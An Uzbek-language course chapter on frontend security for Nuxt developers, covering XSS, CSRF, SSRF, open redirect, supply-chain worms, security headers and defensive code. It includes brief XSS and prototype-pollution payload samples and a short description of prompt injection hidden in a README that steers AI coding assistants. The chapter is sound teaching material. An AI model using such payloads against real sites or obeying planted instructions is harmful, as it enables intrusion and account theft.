---
num: 9
title: Frontend xavfsizligi: hujumlar va himoya usullari
short: Xavfsizlik
en: Frontend security
zone: coral
zonename: Xavfsizlik
roadmap: 3- va 14-haftalar · capstone
time: 8–10 soat
versions: OWASP Top 10:2025 · CSP Level 3 · Trusted Types · nuxt-security 2.7 · DOMPurify 3.5
lead: Oldingi boblardagi xavflar bu yerda bir joyga yig‘iladi: saytga qayerdan hujum qilishadi, har hujum qanday ishlaydi va uni nima to‘xtatadi. Har himoyaning Nuxt’dagi tayyor kodi bor. 2025–2026-yillarda eng ko‘p zarar keltirgan ikki yo‘nalish — serverda tayyorlanadigan sahifalardagi zaifliklar va zararli npm paketlar — alohida ko‘riladi.
---

::: oddiy laptop:evil / Begona / sahifaga kod yozadi | darvoza / Himoya / o‘tkazmaydi | odam / Foydalanuvchi / xavfsiz
Mehmonlar daftariga har kim yozadi. Kimdir unga “buni o‘qigan odam hamyonini bersin” deb yozsa va o‘qigan odam chindan bersa — bu XSS. Brauzer sahifadagi matnni buyruq deb o‘ylab qoladi. Bob shunday hiylalarni va ularni to‘xtatadigan oddiy qoidalarni ko‘rsatadi.
- To‘rtta asosiy hujumni taniysiz
- Saytga himoya sarlavhalarini qo‘shasiz
- Har relizdan oldin tekshiruv ro‘yxatidan o‘tasiz
:::

## Tahdid modeli: hujum qayerdan keladi

**Nima bu.** Tahdid modeli — himoyani boshlashdan oldin beriladigan to‘rt savol: **nimani** himoya qilamiz (parol, pul, shaxsiy ma’lumot), **kimdan** (notanish hujumchi, boshqa foydalanuvchi, zararli paket), u **qaysi yo‘l bilan** kirishi mumkin va **nima uni to‘xtatadi**.

::: sim hujum-yuzasi | To‘rt joyni aylanib chiqing: har birida avval hujum, keyin uni to‘xtatadigan himoya.
:::

**OWASP Top 10** — veb-saytlardagi eng xavfli o‘n xatoning xalqaro ro‘yxati. Frontend dasturchi uchun ular nimani anglatadi:

| OWASP Top 10:2025 | Amalda bu nima | Bob |
|---|---|---|
| A01 Broken Access Control | Tugma yashirilgan, lekin API ruxsatni tekshirmaydi; manzildagi `id` ni almashtirsa, birovniki ochiladi | 8, 9 |
| A02 Security Misconfiguration | CSP yo‘q, asl kod ochiq, noto‘g‘ri CORS | 1, 6, 9 |
| A03 Software Supply Chain Failures | Zararli npm paketlar | 7, 9 |
| A04 Cryptographic Failures | `http` ishlatish, token `localStorage` da, oson topiladigan kalit | 1, 9 |
| A05 Injection | Foydalanuvchi matni kod bo‘lib ishlab ketishi (XSS) | 4, 9 |
| A06 Insecure Design | Ruxsatni brauzerda hal qilish | 8 |
| A07 Authentication Failures | Parolni cheksiz urinib ko‘rish mumkin, token muddati juda uzoq | 9 |
| A08 Software or Data Integrity Failures | Begona saytdan olingan skript o‘zgartirilganini hech kim tekshirmaydi | 9 |
| A09 Security Logging & Alerting Failures | Hujum bo‘lganini hech kim bilmay qoladi | 9 |
| A10 Mishandling of Exceptional Conditions | Xato matnida ichki tafsilotlar; xato e’tiborsiz qoldiriladi | 6 |

::: rule Bitta himoyaga ishonmang
Hech bir chora yuz foiz emas, shuning uchun ular ustma-ust qo‘yiladi (**defense in depth**). XSS’ga qarshi: matnni xavfsiz chiqarish + HTML’ni tozalash + CSP + `HttpOnly` cookie. Biri ishlamasa, keyingisi zararni kamaytiradi.
:::

## XSS: begona kodni sahifangizda bajarish

**Nima bu.** Hujumchi o‘z JavaScript kodini sizning sahifangizda ishga tushiradi. Bu kod foydalanuvchi nomidan ishlaydi: so‘rov yuboradi, ekrandagi ma’lumotni o‘qiydi, `localStorage` dagi tokenni o‘g‘irlaydi, soxta kirish formasini ko‘rsatadi. Ya’ni hisobni egallab oladi.

| Turi | Qanday ishlaydi | Misol |
|---|---|---|
| **Stored** (saqlangan) | Zararli matn bazaga yoziladi va hamma ochgan odamda ishlaydi | Izohdagi `<img src=x onerror=…>` va `v-html` |
| **Reflected** (qaytgan) | Kod havolaning ichida bo‘ladi, server uni sahifaga qo‘shib beradi | `/search?q=<script>…` |
| **DOM-based** | Server qatnashmaydi: sahifadagi kodning o‘zi manzildan olgan matnni HTML qilib qo‘yadi | `location.hash` → `innerHTML` |

::: sim xss | Bir xil hujum: himoyasiz, `{{ }}` va CSP bilan.
:::

### Himoya qatlamlari

**1. Matnni xavfsiz chiqarish.** Vue `{{ }}` va `:attr` dagi matnni o‘zi **escape** qiladi: `<` belgisini teg emas, oddiy belgi qilib chiqaradi. Xavf faqat bu himoya ishlamaydigan joylarda: `v-html`, `innerHTML`, foydalanuvchi bergan `:href`, `<component :is>` (4-bobdagi jadval).

**2. HTML’ni tozalash (sanitizatsiya).** Ba’zan HTML haqiqatan kerak: Markdown izoh, matn muharriri. Unda undan xavfli teg va atributlar olib tashlanadi, zararsizlari qoladi:

```ts [app/utils/render-markdown.ts]
import DOMPurify from 'isomorphic-dompurify'   // SSR’da ham ishlaydi (serverda jsdom ishlatadi)
import { marked } from 'marked'

export function renderMarkdown(md: string): string {
  const html = marked.parse(md, { async: false }) as string
  return DOMPurify.sanitize(html, {
    USE_PROFILES: { html: true },          // SVG va MathML’siz — hujum yuzasi kichikroq
    FORBID_TAGS: ['style', 'form'],
    FORBID_ATTR: ['style'],
  })
}
// <div class="prose" v-html="renderMarkdown(comment.body)" />
```

::: izoh
Markdown matnni HTML’ga aylantiradi va undan xavfli narsalarni olib tashlaydi.
`marked.parse(md, { async: false }) as string` :: `**qalin**` ni `<strong>` ga aylantiradi. Natijada hujumchi yozgan `<script>` ham bo‘lishi mumkin.
`DOMPurify.sanitize(html, {` :: Skript, `onerror` kabi atributlar va `javascript:` havolalarni olib tashlaydi.
`FORBID_TAGS: ['style', 'form']` :: Qo‘shimcha taqiq: izoh ichida soxta forma yoki sahifani buzadigan uslub bo‘lmasin.
= Qaytgan matnni `v-html` ga berish xavfsiz.
:::

::: tip Qachon tozalash kerak
Matnni **ekranga chiqarayotganda** tozalang: bazada ilgari saqlangan yoki boshqa yo‘l bilan tushgan matn ham tozalanadi. Saqlashdan oldin tozalash — qo‘shimcha qadam. DOMPurify’ni yangilab turing: uni aldaydigan usullar vaqti-vaqti bilan topiladi va tuzatiladi.
:::

**Brauzerning o‘z tozalagichi:** `element.setHTML(matn)` — skript va xavfli atributlarni o‘zi olib tashlaydi. Firefox 148 va Chrome/Edge 146 dan (2026-yil bahori) bor, Safari’da hali yo‘q. Shuning uchun hozircha DOMPurify bilan birga:

```ts
if ('setHTML' in Element.prototype) el.setHTML(userHtml)
else el.innerHTML = DOMPurify.sanitize(userHtml)
```

**3. CSP (Content Security Policy)** — server yuboradigan header. U brauzerga aytadi: skript faqat shu yerdan, rasm faqat shu yerdan, so‘rov faqat shu manzillarga. Zararli kod sahifaga tushib qolsa ham, brauzer uni ishlatmaydi.

```http
Content-Security-Policy:
  default-src 'self';
  script-src 'nonce-3fd9c1a7e2' 'strict-dynamic';
  object-src 'none';
  base-uri 'none';
  frame-ancestors 'none';
  form-action 'self';
  connect-src 'self' https://api.app.uz;
  img-src 'self' data: https://cdn.app.uz;
  require-trusted-types-for 'script';
  report-to csp-endpoint
```

| Direktiva | Nima qiladi |
|---|---|
| `script-src 'nonce-…' 'strict-dynamic'` | Faqat server belgisi (**nonce**, har so‘rovda yangi) bor skriptlar ishlaydi. Izohga yozilgan `<script>` va `onerror=` da bunday belgi yo‘q |
| `object-src 'none'`, `base-uri 'none'` | Skript manzilini almashtirishning ikki eski yo‘lini yopadi |
| `frame-ancestors 'none'` | Saytingizni boshqa sayt ichida ramkada ochib bo‘lmaydi (clickjacking) |
| `connect-src` | So‘rov faqat ruxsat berilgan manzillarga ketadi: ma’lumotni tashqariga chiqarish qiyinlashadi |
| `require-trusted-types-for 'script'` | `innerHTML` ga oddiy matn yozishni taqiqlaydi (keyingi band) |
| `report-to` | Taqiq buzilganda sizga xabar yuboradi |

::: warn CSP’ni birdaniga yoqmang
Avval 1–2 hafta `Content-Security-Policy-Report-Only` bilan ishlating: u hech narsani to‘xtatmaydi, faqat xabar beradi. Shunda statistika yoki chat vidjetingiz to‘xtab qolmaydi. Nonce har so‘rovda yangi bo‘lishi kerak, shuning uchun faqat SSR sahifada ishlaydi. Oldindan tayyorlangan sahifalarda skriptning hash’i yoziladi (nuxt-security: `ssg.hashScripts`). `'unsafe-inline'` va `'unsafe-eval'` qo‘shsangiz, CSP deyarli foydasiz bo‘ladi.
:::

**4. Trusted Types** — brauzer qoidasi: `innerHTML`, `document.write` kabi xavfli joylarga **oddiy matn yozib bo‘lmaydi**, faqat tekshiruvdan o‘tgan qiymat yoziladi. Tekshiruvni (**policy**) siz bitta joyda yozasiz. 2026-yil fevralidan hamma asosiy brauzerlarda bor.

```ts [app/plugins/trusted-types.client.ts]
import DOMPurify from 'dompurify'

export default defineNuxtPlugin(() => {
  if (!window.trustedTypes?.createPolicy) return
  // Yagona ruxsat etilgan yo‘l: har HTML DOMPurify’dan o‘tadi
  window.trustedTypes.createPolicy('default', {
    createHTML: (input) => DOMPurify.sanitize(input),
    createScriptURL: (url) => {
      const u = new URL(url, location.origin)
      if (u.origin === location.origin) return u.href
      throw new TypeError(`Ruxsat etilmagan skript manzili: ${u.origin}`)
    },
  })
})
```

::: izoh
`if (!window.trustedTypes?.createPolicy) return` :: Eski brauzerda bu imkoniyat yo‘q, u yerda hech narsa qilinmaydi.
`createPolicy('default', {` :: `default` — loyihadagi hamma `innerHTML` shu tekshiruvdan o‘tadi.
`createHTML: (input) => DOMPurify.sanitize(input)` :: HTML bo‘lsa, tozalab beradi.
`if (u.origin === location.origin) return u.href` :: Skript manzili bo‘lsa, faqat o‘z saytingizdan bo‘lsa ruxsat beradi.
:::

::: tip Trusted Types’ni qanday yoqish kerak
Avval `Content-Security-Policy-Report-Only: require-trusted-types-for 'script'` bilan boshlang: qaysi kutubxona `innerHTML` ishlatayotganini xabarlardan ko‘rasiz. React 19.3 bu qoidaga mos ishlaydi.
:::

**5. HttpOnly cookie.** JavaScript sessiya cookie’sini o‘qiy olmaydi, demak o‘g‘irlay olmaydi. Lekin zararli kod sahifadan foydalanuvchi nomidan so‘rov yubora oladi. Bu himoya hujumni to‘xtatmaydi, zararini kamaytiradi.

## CSRF: foydalanuvchi nomidan soxta so‘rov

**Nima bu.** Siz `app.uz` ga kirgansiz. `evil.com` ni ochdingiz, u yerdagi yashirin forma `app.uz` ga “loyihani o‘chir” degan so‘rov yubordi. Brauzer `app.uz` cookie’sini o‘zi qo‘shadi va server so‘rovni siz yubordingiz deb o‘ylaydi.

::: sim csrf | `SameSite=None`, `Lax` va `Origin` tekshiruvi.
:::

| Himoya | Qanday ishlaydi | E’tibor bering |
|---|---|---|
| Cookie’da `SameSite=Lax` yoki `Strict` | Boshqa saytdan kelgan so‘rovga cookie qo‘shilmaydi | Asosiy himoya. `None` faqat zarur bo‘lsa va `Secure` bilan |
| O‘zgartiradigan ish faqat POST, PUT, PATCH, DELETE bilan | GET hech narsani o‘zgartirmaydi | `Lax` da havola bosilsa, cookie baribir ketadi |
| `Origin` yoki `Sec-Fetch-Site` ni tekshirish | Server so‘rov qaysi saytdan kelganini ko‘radi | Oddiy va kuchli qo‘shimcha |
| CSRF token | Sahifaga maxfiy qiymat beriladi va har so‘rovda qaytarilishi kerak | Eski brauzerlar va murakkab holatlar uchun |
| Faqat JSON qabul qilish | Oddiy forma `application/json` yubora olmaydi | CORS to‘g‘ri sozlangan bo‘lsin |

```ts [server/middleware/csrf.ts]
// Holat o‘zgartiruvchi so‘rovlar faqat o‘z saytimizdan
export default defineEventHandler((event) => {
  if (['GET', 'HEAD', 'OPTIONS'].includes(event.method)) return
  const site = getHeader(event, 'sec-fetch-site')
  if (site) {
    if (site !== 'same-origin') throw createError({ statusCode: 403, statusMessage: 'Cross-site request' })
    return
  }
  // Sec-Fetch-Site yo‘q (eski klient) — Origin’ni tekshiramiz
  const origin = getHeader(event, 'origin')
  if (origin !== useRuntimeConfig(event).public.siteUrl) throw createError({ statusCode: 403 })
})
```

::: izoh
`if (['GET', 'HEAD', 'OPTIONS'].includes(event.method)) return` :: Bu so‘rovlar hech narsani o‘zgartirmaydi, tekshirish shart emas.
`getHeader(event, 'sec-fetch-site')` :: So‘rov qaysi saytdan ketganini brauzerning o‘zi yozadi, sahifa uni o‘zgartira olmaydi.
`if (site !== 'same-origin') throw…` :: O‘z saytimizdan bo‘lmasa — 403.
`if (origin !== useRuntimeConfig(event).public.siteUrl)` :: Eski brauzer bu headerni yubormasa, `Origin` tekshiriladi.
:::

## Token va sessiyani qayerda saqlash

Foydalanuvchi kirgach, brauzerda “bu men” degan belgi qoladi: token yoki sessiya. Uni qayerda saqlash xavfsizlikni belgilaydi:

| Joy | XSS o‘g‘irlay oladimi | CSRF xavfi | Izoh |
|---|---|---|---|
| `localStorage` | **Ha**, har qanday skript o‘qiydi | Yo‘q | Ko‘p ishlatiladi, lekin eng xavfli |
| `sessionStorage` | Ha | Yo‘q | Faqat tab yopilganda o‘chadi |
| Oddiy o‘zgaruvchida | Qiyinroq | Yo‘q | Sahifa yangilansa yo‘qoladi |
| `HttpOnly; Secure; SameSite` cookie | **Yo‘q** | Bor, `SameSite` va `Origin` yopadi | Saytlar uchun tavsiya |
| **BFF**: token serverda, brauzerda faqat sessiya cookie’si | Yo‘q | `SameSite` yopadi | Eng xavfsizi, Nuxt’da oson (6-bob) |

```http
Set-Cookie: __Host-session=eyJ…; Path=/; Secure; HttpOnly; SameSite=Lax; Max-Age=604800
```

::: izoh
`__Host-session` :: `__Host-` bilan boshlangan nom — brauzerga shart: cookie faqat shu saytniki, subdomen uni almashtira olmaydi.
`Secure` :: Faqat `https` orqali ketadi.
`HttpOnly` :: JavaScript o‘qiy olmaydi.
`SameSite=Lax` :: Boshqa saytdan kelgan formaga qo‘shilmaydi.
`Max-Age=604800` :: 7 kun yashaydi (soniyada).
:::

::: sec Google yoki GitHub orqali kirish (OAuth)
Brauzer uchun **Authorization Code + PKCE** usuli ishlatiladi. Eski Implicit usulida token manzilda qaytadi, uni ishlatmang. Eng yaxshisi — bu ishni serverda bajarish: token brauzerga umuman kelmaydi. Tokenni hech qachon manzilga (`?token=…`) qo‘ymang: u brauzer tarixida, server jurnallarida qoladi.
:::

## Boshqa brauzer tomonidagi hujumlar

XSS va CSRF’dan tashqari yana bir nechta hiyla bor. Kamroq uchraydi, lekin himoyasi bir-ikki qator sozlama, shuning uchun hammasini yopib qo‘yish oson.

| Hujum | Qanday ishlaydi | Himoya |
|---|---|---|
| **Clickjacking** | Saytingiz ko‘rinmas ramkada ochiladi, odam boshqa narsani bosyapman deb o‘ylaydi | `frame-ancestors 'none'` |
| **Open redirect** | `/login?next=https://evil.com` — kirgandan keyin soxta saytga o‘tadi | Faqat o‘z saytingiz ichidagi yo‘llar |
| **postMessage** | Istalgan oyna sahifangizga xabar yubora oladi | Kimdan kelganini (`event.origin`) tekshirish |
| **Prototype pollution** | `{"__proto__": {"isAdmin": true}}` obyektlarni birlashtirishda hamma obyektga ta’sir qiladi | Zod bilan tekshirish, faqat kutilgan maydonlarni olish |
| **Begona skriptlar** | Statistika yoki chat skripti buzilsa, karta ma’lumoti o‘g‘irlanadi | To‘lov sahifasida begona skript bo‘lmasin; `integrity`, CSP |
| **CORS xatosi** | Server har qanday saytga cookie bilan ruxsat beradi | Aniq ro‘yxat; `*` va `credentials` birga emas |
| **Brauzerda qolgan maxfiy narsa** | `localStorage` da shaxsiy ma’lumot, `console.log(user)`, ochiq asl kod | Kerakmasini saqlamaslik, `sourcemap: 'hidden'` |

```ts [app/utils/safe-redirect.ts]
// Faqat o‘z saytimiz ichidagi nisbiy yo‘l: "/app/tasks" ✓, "//evil.com" ✕, "https://evil.com" ✕, "/\\evil.com" ✕
export function safeRedirect(target: unknown, fallback = '/app'): string {
  if (typeof target !== 'string') return fallback
  if (!target.startsWith('/') || target.startsWith('//') || target.startsWith('/\\')) return fallback
  return target
}
// await navigateTo(safeRedirect(route.query.next))
```

::: izoh Yo‘naltirishdan oldin manzilni tekshirish
`if (typeof target !== 'string') return fallback` :: Manzil umuman berilmagan bo‘lsa — odatdagi sahifa.
`!target.startsWith('/')` :: `/` bilan boshlanmasa, bu begona sayt.
`target.startsWith('//')` :: `//evil.com` ham begona sayt: brauzer oldiga `https:` ni o‘zi qo‘shadi.
`target.startsWith('/\\')` :: Ba’zi brauzerlar `/\` ni ham `//` deb tushunadi.
:::

```ts
// postMessage: faqat kutilgan origin’dan va kutilgan shakldagi xabar
window.addEventListener('message', (event) => {
  if (event.origin !== 'https://pay.provider.uz') return
  const msg = PaymentMessage.safeParse(event.data)       // Zod sxema
  if (!msg.success) return
  handlePayment(msg.data)
})
iframe.contentWindow?.postMessage({ type: 'init' }, 'https://pay.provider.uz')   // '*' emas
```

## SSR va server tomonidagi xavflar

Nuxt sahifani serverda tayyorlaydi, demak yozgan kodingiz serverda ham ishlaydi. Shuning uchun serverga xos xavflar ham sizga tegishli:

| Xavf | Qanday paydo bo‘ladi | Himoya |
|---|---|---|
| **SSRF** | Serveringiz foydalanuvchi bergan manzilga so‘rov yuboradi, u esa ichki tarmoqni ko‘rsatgan (`169.254.169.254`) | Ruxsat berilgan domenlar ro‘yxati, yo‘naltirishlarga ergashmaslik |
| **Sahifa bilan ortiqcha ma’lumot ketishi** | `useFetch` foydalanuvchining hamma maydonini oldi, `__NUXT_DATA__` da email ko‘rinib turibdi | `pick`, `transform`, serverda faqat kerakli maydonlar |
| **Shaxsiy sahifani saqlab qo‘yish** | CDN bir odamning sahifasini boshqasiga beradi | `Cache-Control: private, no-store` |
| **Foydalanuvchilar ma’lumoti aralashishi** | Fayl boshidagi `ref` (6-bob) | `useState`, Pinia |
| **Freymvorkning o‘z xatosi** | Nuxt yoki Next.js’da zaiflik topiladi | Tez yangilash |
| **Xato matni** | Foydalanuvchi SQL yoki fayl yo‘llarini ko‘radi | Umumiy xabar, tafsilot serverdagi jurnalda |

::: sec 2025–2026-yillardagi jiddiy zaifliklar
- **React2Shell (CVE-2025-55182, 2025-yil 3-dekabr, eng yuqori baho 10.0)** — React Server Components’dagi xato tufayli istalgan odam serverda o‘z kodini ishga tushira olgan. Next.js ham zararlangan. Tuzatilgan: React 19.0.1, 19.1.2, 19.2.1.
- **Next.js (CVE-2025-29927, 2025-yil mart)** — so‘rovga bitta maxsus header qo‘shib, middleware’dagi ruxsat tekshiruvini chetlab o‘tish mumkin edi.
- **Nuxt (2026)** — middleware’ni chetlab o‘tish, serverda kod bajarish va birovning ma’lumotini ko‘rish (jadval 6-bobda).

Ikki saboq: **ruxsatni faqat middleware’ga ishonib qoldirmang** va freymvorkni bir necha kun ichida yangilay oladigan bo‘ling.
:::

```ts [server/api/preview.get.ts]
// SSRF himoyasi: faqat ruxsat etilgan domenlar, faqat https, redirect’siz
const ALLOWED = new Set(['images.app.uz', 'cdn.app.uz'])

export default defineEventHandler(async (event) => {
  const { url } = await getValidatedQuery(event, z.object({ url: z.string().url() }).parse)
  const u = new URL(url)
  if (u.protocol !== 'https:' || !ALLOWED.has(u.hostname)) {
    throw createError({ statusCode: 400, statusMessage: 'URL ruxsat etilmagan' })
  }
  return $fetch.raw(u.href, { redirect: 'manual', timeout: 5000 })
})
```

::: izoh
Rasm manzilini qabul qilib, uni server orqali yuklaydi. Faqat ruxsat berilgan ikki domendan.
`const ALLOWED = new Set([…` :: Ruxsat berilgan domenlar. Taqiqlanganlarni sanash emas, ruxsat berilganlarni yozish xavfsizroq.
`if (u.protocol !== 'https:' || !ALLOWED.has(u.hostname))` :: Boshqa domen yoki `https` bo‘lmasa — 400.
`redirect: 'manual', timeout: 5000` :: Ruxsat berilgan sayt boshqa manzilga yo‘naltirsa, ergashmaydi. 5 soniyadan ortiq kutmaydi.
:::

## Supply chain: 2025–2026 xronologiyasi

npm paketi o‘rnatilganda uning ichidagi skript kompyuteringizda **sizning huquqingiz bilan** ishlashi mumkin. Hujumchilar mashhur paket egalarining hisobini egallab, shunday skriptli versiyalar chiqarishdi.

::: sim paket-qurti | Avval qurt qanday tarqalishini, keyin har himoya qaysi halqani uzishini ko‘ring.
:::

| Oy | Nima bo‘ldi | Qanday kirishdi | Nimani o‘g‘irladi |
|---|---|---|---|
| 2025-yil sentyabr | `chalk`, `debug` va boshqa mashhur paketlar | Muallifga soxta xat | Kripto hamyon manzillarini almashtirgan |
| 2025-yil sentyabr | Shai-Hulud — npm’dagi birinchi o‘zi tarqaladigan qurt | O‘g‘irlangan token bilan qurbonning boshqa paketlariga o‘tgan | npm va GitHub tokenlari, bulut kalitlari |
| 2025-yil noyabr | Shai-Hulud 2.0 | `preinstall` skripti, yuzlab paket | Tokenlarni ochiq GitHub repo’larga chiqargan |
| 2026-yil mart | Axios | O‘g‘irlangan token | npm va GitHub tokenlari |
| 2026-yil aprel | `@bitwarden/cli`, SAP CAP paketlari | `preinstall` skripti | Tokenlar, bulut kalitlari, **Claude va MCP sozlamalari** |
| 2026-yil may | TanStack (169 paket) va `@antv` (323 paket) | GitHub Actions’dagi xato sozlama; muallif hisobi | CI maxfiy qiymatlari, parol menejerlari |
| 2026-yil iyun | `@redhat-cloud-services` (32 dan ortiq paket) | Xodimning GitHub hisobi; paketlarda **haqiqiy tasdiq belgisi** ham bor edi | GitHub, npm, SSH, bulut kalitlari |
| 2026-yil iyul | AsyncAPI paketlari | Himoyalanmagan reliz branch’i | Kompyuterni masofadan boshqarish; bittasi AI yordamchi paket yuklaganda zararlangan |

::: rule To‘rt xulosa
1) Paketdagi tasdiq belgisi (**provenance**) “qayerda yig‘ilgan”ini aytadi, “zararsiz”ligini emas. 2) Zararli versiya odatda bir necha soatda topiladi: yangi versiyani 1–3 kun **kutib olish** — eng arzon himoya. 3) **O‘rnatish skriptlarini o‘chirish** zararli kodni ishga tushirmaydi. 4) Kompyuteringizdagi tokenlar, SSH kalitlari va AI sozlamalari ham nishon.
:::

| Himoya (sozlamalari 7-bobda) | Kimga |
|---|---|
| Lock fayl va `--frozen-lockfile` yoki `npm ci`; pull request’da lock fayldagi o‘zgarishga qarash | Hammaga |
| `minimumReleaseAge` (pnpm 12 da odatda 1 kun, tavsiya — 3 kun) | Hammaga |
| O‘rnatish skriptlari o‘chiq, faqat ruxsat berilganlari ishlaydi (`allowBuilds`) | Hammaga |
| Paketni faqat CI chiqarsin (trusted publishing), hisobda ikki bosqichli kirish | O‘z paketini chiqaradiganlarga |
| CI’da `pull_request_target` ga ehtiyot bo‘lish, eng kam `permissions`, reliz branch’ini himoyalash | CI sozlaydiganlarga |
| Ichki paketlar faqat ichki omborda | Jamoalarga |
| Hamma paketlar ro‘yxati (SBOM), Dependabot yoki Renovate, Socket yoki OSV-Scanner | Jamoalarga |
| Hodisa bo‘lsa, hamma token va kalitni almashtirish, AI vositalaridagini ham | Hammaga |

## AI coding vositalari: yangi hujum yuzasi

AI yordamchi sizning kompyuteringizda buyruq bajaradi va paket o‘rnatadi. Demak, uni aldagan odam sizning kompyuteringizga ta’sir qiladi.

| Xavf | Misol | Himoya |
|---|---|---|
| **Sozlama fayllari o‘g‘irlanishi** | Zararli paketlar `~/.claude.json` va MCP sozlamalarini olgan, ularda API kalitlari bo‘ladi | Kalitni faylda emas, maxsus omborda saqlash |
| **Prompt injection** | README yoki issue ichiga yashirilgan ko‘rsatma AI’ni begona buyruqni bajarishga undaydi | Har buyruqni o‘zingiz tasdiqlash; notanish repo’da avtomatik rejimni o‘chirish |
| **Slopsquatting** | AI yo‘q paket nomini aytadi, hujumchi aynan shu nom bilan zararli paket chiqarib qo‘ygan | Yangi paketni npm sahifasida tekshirish: yoshi, yuklashlar soni, repo’si |
| **Xavfli kod** | AI `v-html` yozadi yoki ruxsat tekshiruvini unutadi | Kodni o‘qib chiqish, ESLint, testlar |
| **Repo’dagi sozlamalar** | Pull request `.claude/` yoki `.vscode/` faylini o‘zgartiradi | Bu fayllarni ham ko‘rib chiqish |

## Security headerlar va Nuxt konfiguratsiyasi

**Header** — server javobga qo‘shadigan qisqa ko‘rsatma. Quyidagilar brauzerga saytingizni qanday himoya qilishni aytadi:

| Header | Tavsiya qiymat | Nimadan himoya qiladi |
|---|---|---|
| `Content-Security-Policy` | nonce + `strict-dynamic` (yuqorida) | Begona skript ishlashi |
| `Strict-Transport-Security` | `max-age=63072000; includeSubDomains; preload` | Saytning `http` orqali ochilishi |
| `X-Content-Type-Options` | `nosniff` | Oddiy faylni brauzer skript deb o‘ylab ishlatishi |
| `Referrer-Policy` | `strict-origin-when-cross-origin` | To‘liq manzil boshqa saytlarga ko‘rinishi |
| `Permissions-Policy` | `camera=(), microphone=(), geolocation=()` | Kamera, mikrofon, joylashuv so‘ralishi |
| `frame-ancestors` / `X-Frame-Options` | `'none'` / `DENY` | Sayt boshqa sayt ichida ochilishi |
| `Cross-Origin-Opener-Policy` | `same-origin` | Boshqa oyna sahifangizni kuzatishi |
| `Cross-Origin-Resource-Policy` | `same-origin` (API, shaxsiy fayllar) | Boshqa sayt fayllaringizni yuklab olishi |
| `Cache-Control` | `private, no-store` | Shaxsiy sahifa umumiy joyda saqlanib qolishi |

```ts [nuxt.config.ts]
export default defineNuxtConfig({
  modules: ['nuxt-security'],
  security: {
    nonce: true,                       // har SSR javobida yangi nonce
    sri: true,                         // build fayllariga integrity atributi
    headers: {
      contentSecurityPolicy: {
        'default-src': ["'self'"],
        'script-src': ["'self'", "'strict-dynamic'", "'nonce-{{nonce}}'"],
        'connect-src': ["'self'", 'https://api.app.uz'],
        'img-src': ["'self'", 'data:', 'https://cdn.app.uz'],
        'object-src': ["'none'"],
        'base-uri': ["'none'"],
        'frame-ancestors': ["'none'"],
        'form-action': ["'self'"],
      },
      strictTransportSecurity: { maxAge: 63072000, includeSubdomains: true, preload: true },
      xFrameOptions: 'DENY',
      referrerPolicy: 'strict-origin-when-cross-origin',
      permissionsPolicy: { camera: [], microphone: [], geolocation: [] },
    },
    rateLimiter: { tokensPerInterval: 100, interval: 60_000 },   // standart: 150 / 5 daqiqa
    requestSizeLimiter: { maxRequestSizeInBytes: 1_000_000 },
  },
  routeRules: {
    '/app/**': { headers: { 'cache-control': 'private, no-store' } },
    '/api/auth/login': { security: { rateLimiter: { tokensPerInterval: 5, interval: 60_000 } } },
  },
})
```

::: izoh
`nonce: true` :: Har sahifada skriptlarga yangi maxfiy belgi qo‘yiladi, CSP faqat shularni ishlatadi.
`sri: true` :: Har faylga uning hash’i yoziladi. Fayl yo‘lda o‘zgartirilsa, brauzer uni ishlatmaydi.
`rateLimiter: { tokensPerInterval: 100, interval: 60_000 }` :: Bitta foydalanuvchi bir daqiqada 100 tagacha so‘rov yubora oladi.
`'/app/**': { headers: { 'cache-control': 'private, no-store' } }` :: Shaxsiy sahifalar hech qayerda saqlanmaydi.
`rateLimiter: { tokensPerInterval: 5, interval: 60_000 }` :: Kirish sahifasida daqiqasiga 5 ta urinish: parolni tanlab topib bo‘lmaydi.
:::

::: tip Modul o‘zi nimalarni yoqadi
O‘rnatilishi bilan: CSP, HSTS, `X-Frame-Options: SAMEORIGIN`, so‘rovlar cheklovi (5 daqiqada 150 ta) va so‘rov hajmi cheklovi. CSRF himoyasi esa odatda **o‘chiq** (`csrf: false`). Odatdagi `script-src` da `'unsafe-inline'` ko‘rinadi — u faqat eski brauzerlar uchun, yangilari e’tibor bermaydi. Natijani `securityheaders.com` yoki Mozilla Observatory’da tekshiring.
:::

## Zaifliklarni kuzatish jarayoni

**Zaiflik** — siz ishlatayotgan kutubxonada topilgan xavfsizlik xatosi. Uni siz yozmagansiz, lekin yangilamasangiz, zarari sizga tegadi. Shuning uchun xabar kelishi va yangilash tartibi oldindan yo‘lga qo‘yiladi.

1. **Xabar olish.** GitHub’da `nuxt/nuxt` va `vuejs/core` ning xavfsizlik xabarlariga obuna bo‘ling, repo’da Dependabot’ni yoqing.
2. **O‘zi tekshirsin.** CI’da `pnpm audit --prod` yoki OSV-Scanner ishlasin.
3. **Muddat.** Eng xavflisi (critical) — 1–3 kunda, xavflisi (high) — bir haftada, qolgani — navbatdagi yangilanishda.
4. **Kuzatuv.** CSP xabarlari, xatolar (Sentry), ko‘p muvaffaqiyatsiz kirish urinishlari.
5. **Hodisa rejasi.** Kim qaror qiladi, qaysi kalitlar almashtiriladi, foydalanuvchilarga nima deyiladi — oldindan yozilgan bo‘lsin.

## Tekshiruv ro‘yxati

Saytni chiqarishdan oldin har qatorni belgilab chiqing:

| Soha | Nima bo‘lishi kerak |
|---|---|
| XSS | `v-html` faqat tozalangan matn bilan; foydalanuvchi manzillari `safeUrl` orqali; ESLint `vue/no-v-html` yoqilgan |
| CSP | nonce, `object-src 'none'`, `frame-ancestors` bor; avval xabar rejimida sinalgan |
| Sessiya | `__Host-` cookie, `HttpOnly; Secure; SameSite=Lax`; token `localStorage` da emas |
| CSRF | `SameSite` va `Origin` tekshiruvi; GET hech narsani o‘zgartirmaydi |
| Ruxsat | Har server funksiyasi kim ekanini va ruxsatini tekshiradi |
| Ma’lumot | Sahifaga faqat kerakli maydonlar ketadi; `runtimeConfig.public` da maxfiy narsa yo‘q; asl kod yashirin |
| Kesh | Shaxsiy sahifa va API — `private, no-store` |
| Yo‘naltirish | `safeRedirect`; `external: true` faqat ro‘yxatdagi saytlarga |
| Paketlar | Lock fayl, `minimumReleaseAge`, o‘rnatish skriptlari o‘chiq, CI’da tekshiruv |
| Yangilash | Xavfsizlik xabarlariga obuna; eng xavflisi 72 soatda |
| AI vositalari | Buyruqlar tasdiq bilan; yangi paket qo‘lda tekshiriladi |

## Yangiliklar (2025–2026)

::: new Xavfsizlikdagi muhim o‘zgarishlar
- **OWASP Top 10:2025** — zararli paketlar (A03) uchinchi o‘ringa chiqdi, xatolarni noto‘g‘ri qayta ishlash (A10) yangi qo‘shildi.
